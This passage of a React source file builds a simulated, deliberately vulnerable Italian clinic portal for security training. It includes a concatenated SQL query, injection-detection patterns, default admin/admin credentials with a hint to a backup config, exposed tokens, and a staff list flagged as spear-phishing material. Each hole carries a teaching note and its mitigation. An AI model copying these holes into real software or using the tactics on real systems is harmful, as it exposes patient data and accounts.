                  <span style={{ fontSize: '0.65rem', color: '#0369a1', fontWeight: 600 }}>· {head}</span>
                  <div style={{ fontSize: '0.68rem', color: '#475569', marginTop: 2 }}>{desc}</div>
                </div>
                <button type="button" onClick={() => onNavigate('https://www.santavenera.lab/referti')} style={{ ...secondaryBtnStyle, fontSize: '0.64rem', whiteSpace: 'nowrap' }}>
                  Referti
                </button>
              </div>
            ))}
          </div>
        )}

        {route === 'referti' && (() => {
          const isStrictId = (q: string) => /^(?:\d{1,5}|sv-\d{4}-\d{4})$/i.test(q.trim());
          const hasChainedMarker = (q: string) => /;|union\s+select/i.test(q);
          const levelCfg: Record<
            'base' | 'error' | 'hardened',
            { label: string; badge: string; desc: string; defense: string; code: string }
          > = {
            base: {
              label: 'Liv. 1 · Base',
              badge: 'CWE-89 · Non protetto',
              desc: 'Concatenazione diretta dell’input nella clausola WHERE: un input anomalo altera la logica della selezione.',
              defense: 'Mitigazione: separare codice SQL e dati tramite query parametrizzate (Prepared Statements).',
              code: `$sql = "SELECT * FROM referti WHERE id = '" . $_POST['id'] . "'";`,
            },
            error: {
              label: 'Liv. 2 · Error-Based',
              badge: 'Debug errori DBMS',
              desc: 'Mostra il rischio dei messaggi di errore grezzi del database esposti al client rispetto alla soppressione errori in produzione.',
              defense: 'Mitigazione: disabilitare display_errors, restituire errori generici (HTTP 400) e registrare i dettagli solo nei log SOC.',
              code: `try { $db->query($sql); } catch (PDOException $e) { error_log($e); http_response_code(400); }`,
            },
            hardened: {
              label: 'Liv. 3 · Concatenate & Hardening',
              badge: 'Prepared + Least Privilege',
              desc: 'Blocca query concatenate/multi-statement con validazione stretta del tipo, Prepared Statements e utente DB a privilegi minimi.',
              defense: 'Difesa completa: solo SELECT su tabella referti, cast intero/whitelist e PDO::ATTR_EMULATE_PREPARES = false.',
              code: `$stmt = $pdo->prepare('SELECT id, paziente, esame, stato FROM referti WHERE id = ?');\n$stmt->execute([(int) $id]);`,
            },
          };
          const cfg = levelCfg[sqlLevel];
          const blockedHardened = sqlLevel === 'hardened' && refertoSubmitted !== null && !isStrictId(refertoSubmitted);
          const errorLevelTriggered =
            sqlLevel === 'error' && refertoSubmitted !== null && (isSyntaxErrorSqli(refertoSubmitted) || !isStrictId(refertoSubmitted));
          const chainedTriggered =
            sqlLevel !== 'hardened' && refertoSubmitted !== null && hasChainedMarker(refertoSubmitted);
          const shownRows =
            refertoSubmitted === null || blockedHardened || errorLevelTriggered
              ? []
              : refertiResult;

          return (
            <div style={{ display: 'flex', flexDirection: 'column', gap: 10 }}>
              <div>
                <h3 style={{ margin: '0 0 2px', fontSize: '0.88rem', color: '#0f3d5e' }}>Area Referti Online</h3>
                <p style={{ margin: 0, fontSize: '0.7rem', color: '#475569' }}>
                  Inserisci il numero di accettazione o codice referto (es. <code>101</code>, <code>102</code>) per consultare l&apos;esito.
                </p>
              </div>

              {/* Selettore 3 livelli didattici SQL (Base / Error-Based / Concatenate & Hardening) */}
              <div style={{ ...cardStyle, background: '#f8fafc', padding: 9 }}>
                <div style={{ display: 'flex', justifyContent: 'space-between', alignItems: 'center', gap: 6, flexWrap: 'wrap', marginBottom: 6 }}>
                  <strong style={{ fontSize: '0.68rem', color: '#0f3d5e', letterSpacing: '0.02em' }}>
                    LIVELLO SICUREZZA SQL (LABORATORIO)
                  </strong>
                  <span style={{ fontSize: '0.6rem', fontFamily: 'var(--font-mono)', background: sqlLevel === 'hardened' ? '#dcfce7' : '#fef3c7', color: sqlLevel === 'hardened' ? '#166534' : '#92400e', padding: '1px 6px', borderRadius: 10, fontWeight: 700 }}>
                    {cfg.badge}
                  </span>
                </div>
                <div style={{ display: 'flex', gap: 5, flexWrap: 'wrap', marginBottom: 7 }}>
                  {(['base', 'error', 'hardened'] as const).map((lvl) => (
                    <button
                      key={lvl}
                      type="button"
                      onClick={() => {
                        setSqlLevel(lvl);
                        setRefertoSubmitted(null);
                      }}
                      style={{
                        padding: '3px 8px',
                        borderRadius: 4,
                        fontSize: '0.64rem',
                        fontWeight: 700,
                        cursor: 'pointer',
                        border: `1px solid ${sqlLevel === lvl ? '#0284c7' : '#cbd5e1'}`,
                        background: sqlLevel === lvl ? '#0284c7' : '#fff',
                        color: sqlLevel === lvl ? '#fff' : '#334155',
                      }}
                    >
                      {levelCfg[lvl].label}
                    </button>
                  ))}
                </div>
                <div style={{ fontSize: '0.66rem', color: '#475569', lineHeight: 1.4, marginBottom: 5 }}>
                  {cfg.desc}
                </div>
                <pre style={{ margin: '0 0 5px', padding: '5px 7px', background: '#0f172a', color: '#93c5fd', borderRadius: 4, fontSize: '0.6rem', overflowX: 'auto' }}>
                  {cfg.code}
                </pre>
                <div style={{ fontSize: '0.64rem', color: '#0f766e', fontWeight: 600 }}>
                  🛡 {cfg.defense}
                </div>
              </div>

              <form
                onSubmit={(ev) => {
                  ev.preventDefault();
                  setRefertoSubmitted(refertoQuery);
                  const blocked = sqlLevel === 'hardened' && !isStrictId(refertoQuery);
                  const err =
                    !blocked &&
                    (isSyntaxErrorSqli(refertoQuery) || (sqlLevel === 'error' && !isStrictId(refertoQuery)));
                  onNetEvent?.({
                    method: 'POST',
                    host,
                    path: `/api/v1/referti.php?level=${sqlLevel}&id=${encodeURIComponent(refertoQuery)}`,
                    status: blocked ? 400 : err ? 500 : 200,
                    type: 'xhr',
                    size: blocked || err ? '0.6 KB' : isSqliInput(refertoQuery) ? '3.4 KB' : '1.1 KB',
                    durationMs: err ? 24 : 48,
                    resHeaders: {
                      ...STD_HEADERS,
                      'Content-Type': 'application/json',
                      'X-SQL-Security-Level': sqlLevel,
                    },
                  });
                }}
                style={{ display: 'flex', gap: 6 }}
              >
                <input
                  value={refertoQuery}
                  onChange={(ev) => setRefertoQuery(ev.target.value)}
                  placeholder="Codice referto (es. 101)"
                  style={{ ...inputStyle, marginTop: 0, flex: 1, fontFamily: 'var(--font-mono)' }}
                />
                <button type="submit" style={primaryBtnStyle}>
                  Consulta
                </button>
              </form>

              {refertoSubmitted !== null && (
                <div style={cardStyle}>
                  {blockedHardened ? (
                    <div style={{ background: '#f0fdf4', border: '1px solid #86efac', borderRadius: 4, padding: 8, fontSize: '0.69rem', color: '#166534' }}>
                      <strong>🛡 INPUT BLOCCATO (Livello 3 — Hardening attivo):</strong>{' '}
                      Validazione stretta e <code>Prepared Statement</code> attivi. Sono accettati solo codici referto numerici (<code>101–104</code>); istruzioni concatenate o operatori SQL vengono trattati come semplici dati o respinti (HTTP 400).
                    </div>
                  ) : errorLevelTriggered ? (
                    <div style={{ background: '#fef2f2', border: '1px solid #fecaca', borderRadius: 4, padding: 8, fontFamily: 'var(--font-mono)', fontSize: '0.66rem', color: '#991b1b' }}>
                      <strong>Livello 2 (Error-Based · Debug esposto):</strong> <code>mysqli_sql_exception</code> rilevata sul parametro <code>id</code>.
                      <div style={{ fontFamily: 'system-ui, sans-serif', color: '#7f1d1d', marginTop: 5 }}>
                        In produzione questo errore non va mai mostrato al client: sopprimere lo stack trace evita la divulgazione dello schema DB (CWE-209 / CWE-89).
                      </div>
                    </div>
                  ) : isSyntaxErrorSqli(refertoSubmitted) ? (
                    <div style={{ background: '#fef2f2', border: '1px solid #fecaca', borderRadius: 4, padding: 8, fontFamily: 'var(--font-mono)', fontSize: '0.67rem', color: '#991b1b' }}>
                      <strong>SQL Error:</strong> errore di sintassi nella query costruita dinamicamente su <code>/api/v1/referti.php</code>.
                      <div style={{ fontFamily: 'system-ui, sans-serif', color: '#7f1d1d', marginTop: 5 }}>
                        La concatenazione diretta dell&apos;input rende la query vulnerabile (CWE-89): passa al <strong>Livello 3</strong> per vedere la difesa con Prepared Statements.
                      </div>
                    </div>
                  ) : (
                    <>
                      {chainedTriggered && (
                        <div style={{ background: '#fff7ed', border: '1px solid #fb923c', color: '#9a3412', padding: '7px 9px', borderRadius: 4, marginBottom: 8, fontSize: '0.68rem' }}>
                          <strong>⚠ RILEVATO TENTATIVO DI QUERY CONCATENATA / MULTI-STATEMENT:</strong>{' '}
                          In assenza di Prepared Statements e di utente DB con privilegi minimi, istruzioni concatenate possono esporre o modificare altre tabelle.
                        </div>
                      )}
                      {isSqliInput(refertoSubmitted) && !chainedTriggered && (
                        <div style={{ background: '#fef2f2', border: '1px solid #f87171', color: '#991b1b', padding: '7px 9px', borderRadius: 4, marginBottom: 8, fontSize: '0.69rem' }}>
                          <strong>⚠ ALTERAZIONE LOGICA DELLA QUERY (CWE-89 / OWASP Injection):</strong>{' '}
                          La concatenazione non sanificata ha modificato la condizione <code>WHERE</code>, restituendo più cartelle del previsto.
                        </div>
                      )}
                      {shownRows.length ? (
                        <table style={{ width: '100%', borderCollapse: 'collapse', fontSize: '0.68rem' }}>
                          <thead>
                            <tr style={{ textAlign: 'left', borderBottom: '1px solid #cbd5e1', color: '#475569' }}>
                              <th style={{ padding: '4px 3px' }}>ID</th>
                              <th style={{ padding: '4px 3px' }}>Paziente</th>
                              <th style={{ padding: '4px 3px' }}>Esame</th>
                              <th style={{ padding: '4px 3px' }}>Stato</th>
                            </tr>
                          </thead>
                          <tbody>
                            {shownRows.map((r) => (
                              <tr key={r.id} style={{ borderBottom: '1px solid #f1f5f9' }}>
                                <td style={{ padding: '5px 3px', fontFamily: 'var(--font-mono)' }}>{r.id}</td>
                                <td style={{ padding: '5px 3px', fontWeight: 600 }}>{r.paziente}</td>
                                <td style={{ padding: '5px 3px' }}>{r.esame}</td>
                                <td style={{ padding: '5px 3px' }}>
                                  <span style={{ background: r.stato === 'Refertato' ? '#dcfce7' : '#fef3c7', color: r.stato === 'Refertato' ? '#166534' : '#92400e', padding: '1px 6px', borderRadius: 10, fontSize: '0.62rem', fontWeight: 700 }}>
                                    {r.stato}
                                  </span>
                                </td>
                              </tr>
                            ))}
                          </tbody>
                        </table>
                      ) : (
                        <div style={{ color: '#64748b', fontSize: '0.71rem' }}>
                          Nessun referto trovato per &quot;{refertoSubmitted}&quot;. Inserisci un codice valido (101–104).
                        </div>
                      )}
                    </>
                  )}
                </div>
              )}
              {noteOn && (
                <div style={noteBoxStyle}>
                  <strong>NOTA DIDATTICA (OWASP Injection / CWE-89):</strong> Confronta i 3 livelli (<em>Base</em>, <em>Error-Based</em>, <em>Concatenate &amp; Hardening</em>) e osserva le risposte HTTP e l&apos;header <code>X-SQL-Security-Level</code> in <strong>&lt;/&gt; DevTools → Network</strong>.
                </div>
              )}
            </div>
          );
        })()}

        {route === 'contatti' && (
          <div style={{ display: 'flex', flexDirection: 'column', gap: 8 }}>
            <h3 style={{ margin: 0, fontSize: '0.88rem', color: '#0f3d5e' }}>Direzione &amp; Contatti Interni</h3>
            {[
              ['AF', 'Dott. Antonio Ferri', 'Direttore Sanitario · Cardiologia', 'primario@santavenera.lab', 'int. 201'],
              ['MR', 'Ing. Marco Rinaldi', 'Responsabile Sistemi Informativi (IT)', 'm.rinaldi@santavenera.lab', 'int. 401'],
              ['EC', 'Elena Conti', 'Responsabile Risorse Umane', 'hr@santavenera.lab', 'int. 310'],
              ['HD', 'Supporto Tecnico IT', 'Helpdesk & Reset Password', 'helpdesk@santavenera.lab', 'int. 402'],
            ].map(([ini, nome, ruolo, mail, ext]) => (
              <div key={mail} style={{ ...cardStyle, display: 'flex', alignItems: 'center', gap: 10 }}>
                <span style={{ width: 32, height: 32, borderRadius: '50%', background: '#e0f2fe', color: '#0369a1', fontWeight: 800, fontSize: '0.72rem', display: 'grid', placeItems: 'center', flexShrink: 0 }}>
                  {ini}
                </span>
                <div style={{ flex: 1 }}>
                  <div style={{ fontWeight: 700, fontSize: '0.75rem' }}>{nome}</div>
                  <div style={{ fontSize: '0.67rem', color: '#64748b' }}>{ruolo} · {ext}</div>
                  <div style={{ fontFamily: 'var(--font-mono)', fontSize: '0.67rem', color: '#0284c7', marginTop: 1 }}>{mail}</div>
                </div>
              </div>
            ))}
            {noteOn && (
              <div style={noteBoxStyle}>
                <strong>NOTA DIDATTICA (OSINT / K1-02):</strong> Elenco pubblico di email, ruoli e numeri interni = base ideale per spear-phishing e pretexting verso l&apos;helpdesk.
              </div>
            )}
          </div>
        )}

        {route === 'admin' && (
          <div style={{ display: 'flex', flexDirection: 'column', gap: 10 }}>
            {loginState === 'ok' ? (
              <div style={{ ...cardStyle, padding: 0, overflow: 'hidden' }}>
                <div style={{ background: '#0f172a', color: '#fff', padding: '8px 12px', display: 'flex', justifyContent: 'space-between', alignItems: 'center' }}>
                  <div>
                    <strong style={{ fontSize: '0.78rem' }}>EHR Console — Amministratore</strong>
                    <span style={{ marginLeft: 8, background: '#dc2626', fontSize: '0.58rem', padding: '1px 6px', borderRadius: 10 }}>MFA OFF</span>
                  </div>
                  <button
                    type="button"
                    onClick={() => {
                      setLoginState('idle');
                      setLoginUser('');
                      setLoginPass('');
                      onCookiesChange?.(DEFAULT_COOKIES);
                    }}
                    style={{ background: 'rgba(255,255,255,0.14)', color: '#fff', border: 0, borderRadius: 4, padding: '2px 8px', fontSize: '0.64rem', cursor: 'pointer' }}
                  >
                    Esci
                  </button>
                </div>
                <div style={{ display: 'flex', gap: 2, background: '#f1f5f9', padding: '4px 8px', borderBottom: '1px solid #e2e8f0' }}>
                  {([
                    ['pazienti', 'Cartelle EHR'],
                    ['sessioni', 'Token OAuth'],
                    ['sistema', 'Sistema & Backup'],
                  ] as const).map(([k, lbl]) => (
                    <button
                      key={k}
                      type="button"
                      onClick={() => setAdminTab(k)}
                      style={{
                        background: adminTab === k ? '#fff' : 'transparent',
                        color: adminTab === k ? '#0f3d5e' : '#475569',
                        border: adminTab === k ? '1px solid #cbd5e1' : '1px solid transparent',
                        borderRadius: 4,
                        padding: '3px 9px',
                        fontSize: '0.67rem',
                        fontWeight: 700,
                        cursor: 'pointer',
                      }}
                    >
                      {lbl}
                    </button>
                  ))}
                </div>
                <div style={{ padding: 11, fontSize: '0.7rem' }}>
                  {adminTab === 'pazienti' && (
                    <div style={{ display: 'flex', flexDirection: 'column', gap: 5 }}>
                      <div style={{ color: '#b91c1c', fontWeight: 700, fontSize: '0.68rem' }}>
                        ⚠ Accesso privilegiato senza MFA (MITRE T1078) — 4 cartelle recenti:
                      </div>
                      {REFERTI_DB.map((r) => (
                        <div key={r.id} style={{ display: 'flex', justifyContent: 'space-between', padding: '4px 6px', background: '#f8fafc', borderRadius: 4 }}>
                          <span><strong>{r.paziente}</strong> · {r.esame}</span>
                          <span style={{ color: '#64748b', fontFamily: 'var(--font-mono)', fontSize: '0.64rem' }}>{r.note}</span>
                        </div>
                      ))}
                    </div>
                  )}
                  {adminTab === 'sessioni' && (
                    <div style={{ display: 'flex', flexDirection: 'column', gap: 6 }}>
                      <div style={{ color: '#475569' }}>Token attivi esportabili (collegato a <code>K5-06 Abuso token OAuth</code>):</div>
                      <pre style={{ margin: 0, padding: 8, background: '#0f172a', color: '#4ade80', borderRadius: 4, fontSize: '0.64rem', overflowX: 'auto' }}>
{`Authorization: Bearer eyJhbGciOiJIUzI1NiJ9.eyJ1c2VyIjoiYWRtaW4iLCJyb2xlIjoiZWhyX2FkbWluIn0.sv2026
Cookie: PHPSESSID=sv9f4a21c8e0b37d1a9c2e; role=admin (HttpOnly=false)`}
                      </pre>
                    </div>
                  )}
                  {adminTab === 'sistema' && (
                    <div style={{ display: 'flex', gap: 7, flexWrap: 'wrap' }}>
                      <button type="button" onClick={() => onNavigate('https://www.santavenera.lab/backup')} style={primaryBtnStyle}>
                        Apri /backup/ →
                      </button>
                      <button type="button" onClick={() => onNavigate('https://www.santavenera.lab/api/v1/status')} style={secondaryBtnStyle}>
                        Diagnostica JSON →
                      </button>
                      <button type="button" onClick={() => onNavigate('https://www.santavenera.lab/wp-login.php')} style={secondaryBtnStyle}>
                        WordPress CMS →
                      </button>
                    </div>
                  )}
                </div>
              </div>
            ) : (
              <div style={{ maxWidth: 330, margin: '4px auto', width: '100%' }}>
                <h3 style={{ margin: '0 0 8px', fontSize: '0.88rem', color: '#0f3d5e' }}>Area Riservata Dipendenti (SSO)</h3>
                <form
                  onSubmit={(ev) => {
                    ev.preventDefault();
                    const u = loginUser.trim().toLowerCase();
                    const p = loginPass.trim();
                    const ok = (u === 'admin' && (p === 'admin' || p === 'password')) || (u === 'operatore' && p === 'Clinica2024!');
                    setLoginState(ok ? 'ok' : 'err');
                    onNetEvent?.({
                      method: 'POST',
                      host,
                      path: '/admin/auth',
                      status: ok ? 200 : 401,
                      type: 'xhr',
                      size: ok ? '1.4 KB' : '0.3 KB',
                      durationMs: 76,
                      resHeaders: {
                        ...STD_HEADERS,
                        ...(ok
                          ? { 'Set-Cookie': 'oauth_token=eyJhbGciOiJIUzI1NiJ9.sv_admin; path=/; SameSite=Lax' }
                          : { 'WWW-Authenticate': 'Bearer realm="santavenera.lab"' }),
                      },
                    });
                    if (ok) {
                      onCookiesChange?.([
                        ...DEFAULT_COOKIES,
                        { name: 'oauth_token', value: 'eyJhbGciOiJIUzI1NiJ9.sv_admin', domain: 'www.santavenera.lab', httpOnly: false, secure: false, sameSite: 'Lax' },
                      ]);
                    }
                  }}
                  style={{ ...cardStyle, display: 'flex', flexDirection: 'column', gap: 9 }}
                >
                  <label style={{ fontSize: '0.69rem', fontWeight: 600 }}>
                    Username
                    <input value={loginUser} onChange={(e) => setLoginUser(e.target.value)} placeholder="es. admin" style={inputStyle} />
                  </label>
                  <label style={{ fontSize: '0.69rem', fontWeight: 600 }}>
                    Password
                    <input type="password" value={loginPass} onChange={(e) => setLoginPass(e.target.value)} placeholder="••••••••" style={inputStyle} />
                  </label>
                  {loginState === 'err' && (
                    <div style={{ color: '#b91c1c', fontSize: '0.69rem', background: '#fef2f2', padding: '5px 7px', borderRadius: 4 }}>
                      Autenticazione fallita (401). {noteOn ? 'Suggerimento: controlla /backup/config.php.bak (admin / admin).' : ''}
                    </div>
                  )}
                  <button type="submit" style={{ ...primaryBtnStyle, width: '100%', padding: '7px 10px' }}>
                    Accedi al portale staff
                  </button>
                </form>
              </div>
            )}
          </div>
        )}
      </main>

      {/* GDPR Cookie Banner */}
      {!cookieDismissed && (
        <div style={{ background: '#0f172a', color: '#cbd5e1', padding: '7px 14px', fontSize: '0.64rem', display: 'flex', justifyContent: 'space-between', alignItems: 'center', gap: 8, flexWrap: 'wrap' }}>
          <span>
            Questo portale usa cookie tecnici (<code>PHPSESSID</code>) per la gestione della sessione.
          </span>
          <button
            type="button"
            onClick={() => setCookieDismissed(true)}
            style={{ background: '#0284c7', color: '#fff', border: 0, borderRadius: 4, padding: '3px 9px', fontSize: '0.63rem', fontWeight: 700, cursor: 'pointer' }}
          >
            Accetta
          </button>
        </div>
      )}

      {/* Footer */}
      <footer style={{ background: '#e2e8f0', borderTop: '1px solid #cbd5e1', padding: '6px 14px', fontSize: '0.62rem', color: '#475569', display: 'flex', justifyContent: 'space-between', flexWrap: 'wrap', gap: 6 }}>
        <span>© 2026 Clinica Santa Venera S.r.l. · P.IVA 04829100721</span>
        <span style={{ fontFamily: 'var(--font-mono)' }}>Apache/2.4.69 (Debian) · PHP 8.2.18</span>
      </footer>
    </div>
  );
};

const cardStyle: React.CSSProperties = {
  background: '#fff',
  border: '1px solid #e2e8f0',
  borderRadius: 7,
  padding: 10,
  boxShadow: '0 1px 2px rgba(15,23,42,0.04)',
};

const inputStyle: React.CSSProperties = {
  display: 'block',
  width: '100%',
  marginTop: 3,
  padding: '5px 8px',
  border: '1px solid #cbd5e1',
  borderRadius: 5,
  fontSize: '0.73rem',
  background: '#fff',
  color: '#0f172a',
};

const primaryBtnStyle: React.CSSProperties = {
  background: '#0f3d5e',
  color: '#fff',
  border: 0,
  borderRadius: 5,
  padding: '5px 11px',
  fontSize: '0.71rem',
  fontWeight: 600,
  cursor: 'pointer',
};

const secondaryBtnStyle: React.CSSProperties = {
  background: '#fff',
  color: '#0f3d5e',
  border: '1px solid #cbd5e1',
  borderRadius: 5,
  padding: '4px 9px',
  fontSize: '0.69rem',
  fontWeight: 600,
  cursor: 'pointer',
};

const linkBtnStyle: React.CSSProperties = {
  background: 'none',
  border: 0,
  padding: 0,
  color: '#0284c7',
  textDecoration: 'underline',
  cursor: 'pointer',
  fontFamily: 'inherit',
  fontSize: 'inherit',
  textAlign: 'left',
};

const noteBoxStyle: React.CSSProperties = {
  marginTop: 10,
  padding: '7px 10px',
  background: '#fef9c3',
  border: '1px solid #eab308',
  borderRadius: 5,
  fontFamily: 'system-ui, sans-serif',
  fontSize: '0.68rem',
  color: '#713f12',
};
